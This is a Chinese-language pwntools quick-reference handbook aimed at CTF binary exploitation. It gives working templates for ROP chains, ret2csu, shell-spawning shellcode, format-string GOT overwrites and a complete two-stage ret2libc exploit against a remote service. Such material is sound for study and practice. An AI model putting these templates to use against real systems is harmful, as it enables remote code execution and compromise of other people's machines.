# pwntools 实战速查手册

本手册汇集 pwntools 实战中最高频的用法，按场景组织，方便快速查阅。

## 基础设置

```python
from pwn import *

# 架构设置
context.arch = 'amd64'  # 'i386', 'arm', 'aarch64', 'mips'
context.bits = 64
context.endian = 'little'
context.os = 'linux'

# 日志级别
context.log_level = 'info'  # 'debug' 显示所有 IO，'error' 静默

# 加载二进制
context.binary = elf = ELF('./vuln')
libc = ELF('./libc.so.6')

# 设置远程地址
HOST, PORT = 'chal.example.com', 1337

# 连接模式（支持 REMOTE/GDB 参数切换）
def conn():
    if args.REMOTE:
        return remote(HOST, PORT)
    if args.GDB:
        return gdb.debug('./vuln', gdbscript='b *main+0x123\nc')
    return process('./vuln')

p = conn()
```

## IO 操作

### 发送

```python
p.sendline(payload)           # 发送 + 换行
p.sendlineafter(b'prompt: ', payload)  # 等到 prompt 再发送
p.sendafter(b'prompt: ', payload)      # 等到 prompt 再发送（不加换行）
p.send(payload)               # 原始发送
p.sendline(b'')               # 发送空行

# 批量发送多个选项
for i in range(10):
    p.sendlineafter(b'> ', str(i).encode())
```

### 接收

```python
p.recv(n)                     # 接收 n 字节
p.recvline()                  # 接收一行（含换行符）
p.recvuntil(b'marker')        # 接收到 marker（不含 marker）
p.recvuntil(b'marker', drop=True)  # 接收并丢弃 marker
p.recvline_contains(b'flag')  # 接收含指定内容的行
p.clean()                     # 清空缓冲区

# 接收数字
p.recvuntil(b'number: ')
num = int(p.recvline().strip())

# 接收并解析 leak
p.recvuntil(b'leak: ')
leak = u64(p.recv(6).ljust(8, b'\x00'))  # 64 位，补齐 8 字节
leak = u32(p.recv(4))                       # 32 位
```

### 交互

```python
p.interactive()              # 进入交互模式（拿 shell 后用）
p.close()                    # 关闭连接
```

## 调试

### gdb.attach

```python
p = process('./vuln')
gdb.attach(p, '''
    b *main+0x123
    b *0x401234
    commands
        telescope $rsp 20
        continue
    end
    set follow-fork-mode child
''')
```

### gdb.debug

```python
p = gdb.debug('./vuln', '''
    set follow-fork-mode child
    b main
    b *0x401234
    continue
''')
```

### 用 core dump 找偏移

```python
p = process('./vuln')
p.sendline(cyclic(200))
p.wait()
core = p.corefile
offset = cyclic_find(core.fault_addr)  # 或 core.read(core.rsp, 4)
```

## 打包/解包

```python
# 64 位
p64(0xdeadbeef)          # 打包为 8 字节小端
u64(b'\xef\xbe\xad\xde\x00\x00\x00\x00')  # 解包
u64(p.recv(6).ljust(8, b'\x00'))  # 接收 6 字节补齐解包

# 32 位
p32(0xdeadbeef)
u32(b'\xef\xbe\xad\xde')

# 任意位数
pack(0x1234, 64)
unpack(b'\x34\x12', 16)

# flat（自动扁平化列表）
payload = flat([
    b'A' * 0x40,
    0x401234,        # pop rdi
    0x602000,        # /bin/sh
    0x401000,        # system
])
```

## ROP 链构造

### 手动构造

```python
pop_rdi = 0x0000000000401383
ret     = 0x000000000040101a
system  = libc.sym['system']
binsh   = next(libc.search(b'/bin/sh\x00'))

payload  = b'A' * 0x48
payload += p64(ret)              # 栈对齐
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(system)
```

### ROP 类自动构造

```python
rop = ROP(elf)
rop.call(elf.plt['puts'], [elf.got['puts']])
rop.call(elf.sym['main'])
payload  = b'A' * 0x48
payload += rop.chain()
```

### ret2csu

```python
csu_pop = 0x40119a   # pop rbx,rbp,r12,r13,r14,r15; ret
csu_call = 0x401180  # mov rdx,r15; mov rsi,r14; mov edi,r13d; call [r12+rbx*8]

def ret2csu(rdi, rsi, rdx, call_target):
    chain  = p64(csu_pop)
    chain += p64(0)              # rbx = 0
    chain += p64(1)              # rbp = 1
    chain += p64(call_target)    # r12
    chain += p64(rdi)            # r13 -> edi
    chain += p64(rsi)            # r14 -> rsi
    chain += p64(rdx)            # r15 -> rdx
    chain += p64(csu_call)
    chain += b'\x00' * 56        # 7 * 8 bytes (rbx..r15)
    return chain
```

## ELF 操作

```python
elf = ELF('./vuln')
libc = ELF('./libc.so.6')

# 符号
elf.plt['puts']        # PLT 地址
elf.got['puts']        # GOT 地址
elf.sym['main']        # 符号地址
libc.sym['system']     # libc 符号
libc.sym['__free_hook']

# 字符串
next(libc.search(b'/bin/sh\x00'))
next(elf.search(b'/bin/sh'))

# 段地址
elf.bss()              # .bss 段首地址
elf.address            # 基址（PIE 时为 0，设置后为真实地址）

# 设置 PIE 基址
elf.address = leaked - elf.sym['main']
libc.address = leaked - libc.sym['puts']
```

## Shellcode

```python
# 常用 shellcode
shellcode = shellcraft.amd64.linux.sh()
shellcode = shellcraft.amd64.linux.cat('flag.txt')
shellcode = shellcraft.amd64.linux.execve('/bin/sh', 0, 0)
shellcode = shellcraft.amd64.linux.read(0, 'bss', 0x100)

# ORW（open/read/write flag）
shellcode = shellcraft.amd64.linux.cat('flag')

# 编译
asm(shellcode)

# 自定义 shellcode
shellcode = asm('''
    xor rax, rax
    xor rdi, rdi
    mov rsi, rsp
    xor rdx, rdx
    mov al, 59
    syscall
''', arch='amd64')
```

## libc-database

```bash
# 本地反查
cd ~/libc-database
./find puts 0x6f0 read 0xfd

# 下载所有 ubuntu libc
./get ubuntu debian

# pwntools 在线查询
from pwnlib.libcdb import search_by_symbol_offsets
libs = search_by_symbol_offsets({'puts': 0x6f0, 'read': 0xfd})
```

## 格式化字符串

```python
from pwnlib.fmtstr import fmtstr_payload

# 自动生成 payload
# writes: {addr: value}
writes = {elf.got['printf']: elf.sym['system']}
payload = fmtstr_payload(offset, writes)  # offset = 格式化字符串在栈上的位置

# 手动找 offset
for i in range(1, 50):
    p = process('./vuln')
    p.sendline(f'AAAA%{i}$p'.encode())
    leak = p.recvline()
    if b'41414141' in leak:
        print(f'offset = {i}')
        break
```

## 常见模式

### ret2libc 完整模板

```python
#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./vuln')
libc = ELF('./libc.so.6')

def conn():
    if args.REMOTE:
        return remote('host', 1337)
    if args.GDB:
        return gdb.debug('./vuln', gdbscript='b *vuln\nc')
    return process('./vuln')

OFFSET = 0x48
pop_rdi = 0x401383
ret     = 0x40101a

p = conn()

# Stage 1: leak libc
p.recvuntil(b'> ')
p.sendline(flat({
    OFFSET: [pop_rdi, elf.got['puts'], elf.plt['puts'], elf.sym['main']]
}))
leak = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.sym['puts']
log.success(f'libc = {hex(libc.address)}')

# Stage 2: shell
binsh = next(libc.search(b'/bin/sh\x00'))
p.recvuntil(b'> ')
p.sendline(flat({
    OFFSET: [ret, pop_rdi, binsh, libc.sym['system']]
}))
p.interactive()
```

### 远程稳定化技巧

```python
# 禁用 Nagle，小包立即发送
p.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)

# 精确等待，不用 sleep
p.recvuntil(b'$ ')  # shell prompt

# 超时保护
p = remote(host, port, timeout=5)
p.recvall(timeout=3)  # 接收所有剩余数据

# 多次跑验证稳定性
success = 0
for i in range(20):
    try:
        p = remote(host, port)
        # ... exploit ...
        p.sendline(b'echo PWNED')
        if b'PWNED' in p.recvline():
            success += 1
        p.close()
    except:
        pass
print(f'Success rate: {success}/20')
```

## 调试命令速查（pwndbg/GEF）

```text
# pwndbg
checksec            # 保护机制
vmmap               # 内存映射
telescope $rsp 30   # 栈查看
got                 # GOT 表
heap bins           # 所有 bin
tcache              # tcache 详情
search '/bin/sh'    # 搜索字符串
context             # 自动显示寄存器+栈+代码
ropgadget           # 内嵌 gadget 搜索
nearpc              # 当前指令附近反汇编

# GEF
checksec
vmmap
stack 30            # 栈查看
got
heap bins
search-pattern "/bin/sh"
context
```

## 常见错误与解决

| 错误 | 原因 | 解决 |
|------|------|------|
| `movaps` SIGSEGV | 栈未 16 字节对齐 | 加一个 `ret` gadget |
| 本地通远程崩 | libc 版本不对 | libc-database 反查 |
| 收不到数据 | 没等 prompt | 用 `recvuntil` 不用 `sleep` |
| `EOFError` | 程序崩溃 | 检查 payload 长度/值 |
| recv 阻塞 | 程序没输出 | 用 `p.recv(timeout=2)` |
| `u64` 报错 | 数据不足 8 字节 | `ljust(8, b'\x00')` |

## 参考

- 栈溢出：见 overflow-basics.md
- ROP：见 rop-and-shellcode.md
- 格式化字符串：见 format-string.md
